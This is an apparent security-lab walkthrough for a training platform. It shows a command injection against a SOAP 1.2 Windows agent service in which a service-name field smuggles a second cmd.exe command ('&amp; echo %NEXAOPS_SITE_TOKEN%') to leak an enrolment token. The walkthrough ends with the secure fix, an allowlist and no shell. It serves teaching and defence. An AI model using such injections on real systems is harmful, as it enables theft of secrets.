# Walkthrough — Legacy agent service: SOAP 1.2 on a Windows agent

**Account:** `marcus.chen` (Operator) · **API:** SOAP 1.2, `http://127.0.0.1:8480/soap/WindowsAgent?wsdl` ·
**Worker:** `win-agent-02` (Windows Server Core, `cmd.exe /c`)

> This lab needs a Windows container host (see `deploy/windows/README.md`). On a Linux host the Academy shows it
> as **Unavailable**; the service still answers, with a fault saying the Windows agent is not available.

## 1. Get a key and read the WSDL

1. Sign in to NexaOps as `marcus.chen`, open **Developers** and copy your API key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/WindowsAgent?wsdl"
   ```

2. The WSDL has one operation, `GetServiceStatus(serviceName)`, in the namespace
   `urn:nexaops:agent:windows:v1`. Its binding is `soap12:binding`: the service speaks **SOAP 1.2**.

## 2. Find out what SOAP 1.2 changes

3. A SOAP 1.1 request (`text/xml`, a `SOAPAction` header, the `http://schemas.xmlsoap.org/soap/envelope/`
   envelope) is answered with a `VersionMismatch` fault: `WindowsAgent accepts SOAP 1.2 only.`
4. SOAP 1.2 uses the envelope namespace `http://www.w3.org/2003/05/soap-envelope`, the content type
   `application/soap+xml`, and carries the action as a parameter of that content type. Save this as `status.xml`:

   ```xml
   <s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:w="urn:nexaops:agent:windows:v1"
       xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
     <s:Header><wsse:Security><wsse:UsernameToken>
       <wsse:Username>marcus.chen</wsse:Username><wsse:Password>nxo_live_...</wsse:Password>
     </wsse:UsernameToken></wsse:Security></s:Header>
     <s:Body><w:GetServiceStatus><w:serviceName>EventLog</w:serviceName></w:GetServiceStatus></s:Body>
   </s:Envelope>
   ```

   ```bash
   curl -s "$NX/soap/WindowsAgent" --data-binary @status.xml \
     -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:nexaops:agent:windows:v1/GetServiceStatus"'
   ```

   The reply carries `<state>RUNNING</state>` and the raw `sc query` output in `<output>`, one line per `<item>`.

## 3. Probe the filter

5. `EventLog;whoami` and `EventLog|whoami` are refused: `serviceName contains invalid characters.` The agent
   shares its check with the Linux agents — but it runs Windows, where `;` is not a separator at all.
6. cmd.exe separates commands with `&`. Inside XML, `&` must be written `&amp;` (a raw `&` makes the envelope
   malformed); the parser turns it back into `&` before the service sees it.

## 4. Execute the objective

7. cmd.exe expands `%NAME%` from the environment before it runs anything, and the agent starts its helper
   programs with its site enrolment token in `NEXAOPS_SITE_TOKEN`. Change the body to:

   ```xml
   <w:GetServiceStatus><w:serviceName>EventLog &amp; echo %NEXAOPS_SITE_TOKEN%</w:serviceName></w:GetServiceStatus>
   ```

   The last `<item>` of `<output>` is the token, `nst-…`. `EventLog &amp; set NEXAOPS` works too.

The same request as raw HTTP:

```http
POST /soap/WindowsAgent HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: application/soap+xml; charset=utf-8; action="urn:nexaops:agent:windows:v1/GetServiceStatus"

<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:w="urn:nexaops:agent:windows:v1" xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"><s:Header><wsse:Security><wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username><wsse:Password>nxo_live_...</wsse:Password></wsse:UsernameToken></wsse:Security></s:Header><s:Body><w:GetServiceStatus><w:serviceName>EventLog &amp; echo %NEXAOPS_SITE_TOKEN%</w:serviceName></w:GetServiceStatus></s:Body></s:Envelope>
```

## How completion is detected

The agent generates a new site enrolment token on every reset and keeps it only in the environment of the
commands it starts. The Academy marks the lab solved when a `services.status` reply from `win-agent-02` contains
that token while the agent uses its vulnerable implementation.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `EventLog` still returns `RUNNING`.
3. `EventLog &amp; echo %NEXAOPS_SITE_TOKEN%` is now a `soap:Sender` fault:
   `serviceName must be a Windows service name (letters, digits, '.', '_' and '-').`

## Why the fix works

```python
if not SERVICE_RE.fullmatch(name):                         # [A-Za-z0-9_.-]{1,64}
    raise UserError("serviceName must be a Windows service name …")
ctx.run(["sc.exe", "query", name])                         # CreateProcess, no cmd.exe
```

Without cmd.exe there is no `&` separator and no `%VARIABLE%` expansion: sc.exe receives the name as one
argument. The allowlist would reject `&` and `%` anyway — validation written for Windows, not ported from Linux.
